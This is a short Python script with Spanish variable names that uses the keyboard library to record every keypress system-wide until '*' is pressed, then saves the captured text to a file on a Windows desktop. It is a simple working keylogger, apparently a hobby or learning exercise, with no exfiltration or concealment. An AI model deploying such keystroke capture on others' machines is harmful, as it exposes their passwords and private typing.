import keyboard

escrito = []

def IKWYD(event):
    tecla = event.name
    if tecla == "enter" or tecla == "space":
        tecla = " "
    elif tecla == "*":
        print("Chaocheo")
    escrito.append(tecla)

keyboard.on_press(IKWYD)
keyboard.wait("*")  

texto_final = "".join(escrito)

with open(r"C:\Users\usuario\Desktop\textito.txt", "w", encoding="utf-8") as archivo:
    archivo.write(texto_final)

print(escrito)

